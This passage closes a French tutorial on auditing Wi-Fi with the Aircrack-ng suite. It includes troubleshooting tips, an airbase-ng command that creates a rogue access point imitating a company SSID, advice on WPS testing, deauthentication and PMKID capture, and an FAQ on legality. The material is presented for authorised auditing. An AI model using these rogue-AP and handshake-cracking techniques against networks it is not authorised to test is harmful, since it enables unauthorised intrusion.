- **Erreur de compilation depuis les sources :** vérifiez que toutes les dépendances listées à l’étape 1 sont installées, en particulier libnl-3-dev et libssl-dev qui manquent souvent sur une Debian minimale. Un message mentionnant un fichier .h introuvable pointe presque toujours vers une dépendance de développement absente plutôt qu’un bug du code source.
- **hcxpcapngtool introuvable :** installez le paquet hcxtools séparément avec `sudo apt install hcxtools`, il n’est pas inclus par défaut dans le paquet aircrack-ng malgré son usage fréquent dans ce même flux de travail.
- **Hashcat ne détecte pas le GPU :** vérifiez l’installation des pilotes propriétaires (NVIDIA ou ROCm pour AMD) et la sortie de `hashcat -I` qui doit lister le périphérique. Une machine virtuelle sans passthrough GPU ne peut de toute façon pas exploiter l’accélération matérielle, même avec les bons pilotes installés côté hôte.
- **Le canal de la box change automatiquement :** de nombreux routeurs français activent le DFS (Dynamic Frequency Selection) sur la bande 5 GHz, ce qui change le canal en cours d’audit dès qu’un radar est détecté à proximité. Mieux vaut cibler la bande 2,4 GHz, plus stable, pour un test qui ne nécessite pas d’interrompre la capture en cours de route.

## Étendre l’audit : détecter un faux point d’accès avec airbase-ng

La suite Aircrack-ng inclut un outil rarement mentionné dans les tutoriels centrés sur le cassage de clé : **airbase-ng**, qui permet de créer un point d’accès logiciel. Dans un audit plus poussé, il sert surtout à un usage défensif : simuler un faux point d’accès reprenant le SSID d’une entreprise pour évaluer si des postes clients s’y connectent automatiquement, un comportement révélateur d’une mauvaise configuration des profils Wi-Fi enregistrés sur les machines de l’organisation.

```
sudo airbase-ng -e "SSID-Entreprise" -c 6 wlan0mon
```

Si un poste se connecte spontanément à ce faux point d’accès sans aucune interaction utilisateur, cela révèle un profil Wi-Fi enregistré sans vérification du certificat ou de l’identité du réseau légitime, une faille qui expose à des attaques de type Evil Twin bien au-delà du simple cassage de passphrase couvert dans ce tutoriel. Ce test complète utilement un audit de périmètre plus large, en particulier dans les environnements où plusieurs points d’accès légitimes portent le même SSID sur des étages différents d’un même bâtiment.

## Astuces avancées pour aller plus loin

Pour un audit plus rigoureux, plusieurs pratiques distinguent un test amateur d’un test professionnel. D’abord, tester systématiquement le WPS s’il reste actif, une fonctionnalité historiquement fragile qui contourne complètement la robustesse de la passphrase WPA2. Ensuite, croiser les résultats obtenus via Aircrack-ng avec un scan [Nmap](https://tech-insider.org/fr/nmap-scanner-reseau-tutoriel-2026/) une fois l’accès obtenu, pour évaluer l’exposition réelle des appareils connectés au réseau compromis, plutôt que de s’arrêter à la seule clé Wi-Fi. Enfin, pour les audits réguliers en entreprise, l’automatisation via le script présenté à l’étape 13 peut être enrichie d’une exportation automatique vers un gestionnaire de tickets, afin de suivre la remédiation dans le temps plutôt que de produire un rapport figé sans suivi.

Sur le plan matériel, disposer de deux cartes Wi-Fi simultanées, l’une dédiée à la capture continue sur le canal cible et l’autre à l’injection de trames de désauthentification, réduit les pertes de paquets par rapport à une carte unique qui alterne entre les deux tâches. C’est une pratique courante chez les auditeurs qui interviennent sur plusieurs SSID dans la même journée. Pour se tenir informé des vulnérabilités touchant les points d’accès eux-mêmes, la base [CVE.org](https://www.cve.org/) et la [National Vulnerability Database](https://nvd.nist.gov/) du NIST restent les références de suivi, en complément de notre propre [guide sur le suivi des CVE avec OpenCVE](https://tech-insider.org/fr/opencve-suivi-cve-kev-tutoriel-2026/).

## Foire aux questions

### Aircrack-ng est-il légal en France ?

L’outil lui-même est parfaitement légal à télécharger et installer, disponible sur le [site officiel du projet](https://www.aircrack-ng.org/). C’est l’usage qui détermine la légalité : auditer son propre réseau ou un réseau pour lequel une autorisation écrite existe est licite, tandis qu’accéder sans droit au réseau d’un tiers relève de l’article 323-1 du Code pénal, avec des peines pouvant aller jusqu’à 7 ans d’emprisonnement et 300 000 € d’amende dans les cas les plus graves.

### Aircrack-ng peut-il casser un réseau WPA3 ?

Non, pas dans son fonctionnement documenté actuel. La suite détecte les réseaux WPA3-SAE via airodump-ng, mais l’échange SAE empêche le cassage offline classique du handshake tel que décrit dans ce tutoriel pour WPA2.

### Quelle est la différence entre Aircrack-ng et Wifite2 ?

Aircrack-ng fournit les briques individuelles (mode moniteur, capture, injection, cassage), tandis que Wifite2 orchestre automatiquement ces mêmes briques, y compris via Hashcat et hcxdumptool, pour accélérer un audit répété sur plusieurs réseaux sans taper chaque commande manuellement.

### Faut-il obligatoirement un GPU pour casser un handshake WPA2 ?

Non, aircrack-ng fonctionne entièrement en CPU. Un GPU via Hashcat accélère considérablement le traitement sur de grandes wordlists ou des attaques par masque, mais reste optionnel pour un audit ponctuel avec une liste de taille raisonnable.

### Pourquoi ma carte Wi-Fi ne passe-t-elle pas en mode moniteur ?

Le plus souvent, le chipset ou le pilote installé ne fait pas partie de la famille mac80211 recommandée par le projet Aircrack-ng, dont la matrice de compatibilité est publiée sur le [site de Kali Linux](https://www.kali.org/tools/aircrack-ng/). Vérifier cette compatibilité avant l’achat évite cette déconvenue, un chipset Atheros AR9271 comme celui de l’Alfa AWUS036NHA reste une valeur sûre.

### Qu’est-ce que le PMKID et pourquoi simplifie-t-il l’audit ?

Le PMKID est un identifiant transmis dans le premier message EAPOL d’une connexion WPA/WPA2, capturable sans attendre ni provoquer la reconnexion d’un client existant. Cela rend l’audit plus discret et plus rapide qu’une désauthentification classique, mais reste limité aux réseaux qui exposent ce champ et n’est pas applicable au WPA3-SAE pur.

### Comment savoir si mon propre réseau est vulnérable sans casser ma propre clé ?

Il suffit de tester sa passphrase actuelle contre une wordlist reconnue avec aircrack-ng ou Hashcat après capture d’un handshake sur son propre point d’accès. Si la clé n’apparaît dans aucune liste standard ni dans une wordlist contextualisée générée avec crunch, le principal risque résiduel se déplace vers les vulnérabilités du firmware du routeur, à surveiller via les correctifs publiés régulièrement par le fabricant et par son fournisseur d’accès pour les box comme la Freebox, la Livebox ou la Bbox.

### Existe-t-il une alternative graphique à Aircrack-ng pour les débutants ?

Wifite2 apporte une automatisation en ligne de commande simplifiée, mais reste un outil terminal. Pour une prise en main progressive, il est recommandé de maîtriser d’abord les commandes manuelles détaillées dans ce tutoriel avant de s’appuyer sur des scripts d’automatisation, afin de comprendre chaque résultat produit plutôt que de traiter la suite comme une boîte noire.

## Tendances

1. [Frigos Piratés en France : 50°C, Au Moins Six Enseignes Visées [2026]](https://tech-insider.org/fr/piratage-frigos-france-pourquoi-hackers-supermarches-2026/)
2. [Failles PHP : près de 30 M de Sites Exposés [2026]](https://tech-insider.org/fr/failles-php-30-millions-sites-vulnerables-10-jours-apres-2026/)
3. [Frigos Piratés : 6 Pays Européens Touchés en 1 Nuit [2026]](https://tech-insider.org/fr/cyberattaque-frigos-europe-6-pays-danfoss-2026/)
4. [Émulateur Switch 2 : NxEmu en 13 Étapes [2026]](https://tech-insider.org/fr/emulateur-switch-2-nxemu-2026/)
5. [Clés Switch (prod.keys) : Dumper en 13 Étapes, 45 Min [2026]](https://tech-insider.org/fr/cles-switch-prod-keys-dumper-eden-android-2026/)

![Nadia Dubois](https://tech-insider.org/wp-content/uploads/2026/03/ti-author-nadia.jpg)

#### [Nadia Dubois](https://tech-insider.org/fr/author/nadia-dubois/)

AI & Innovation Editor

Nadia Dubois est rédactrice IA & Innovation chez Tech Insider, où elle suit l'évolution rapide de l'intelligence artificielle. Elle a précédemment couvert l'IA et les startups pour La Tribune et contribué à la couverture européenne du MIT Technology Review. Nadia est spécialisée dans l'IA générative, la régulation de l'IA et l'intersection entre technologie et politique industrielle européenne. Elle est diplômée de Sciences Po Paris en linguistique computationnelle et journalisme.

[Voir tous les articles](https://tech-insider.org/fr/author/nadia-dubois/)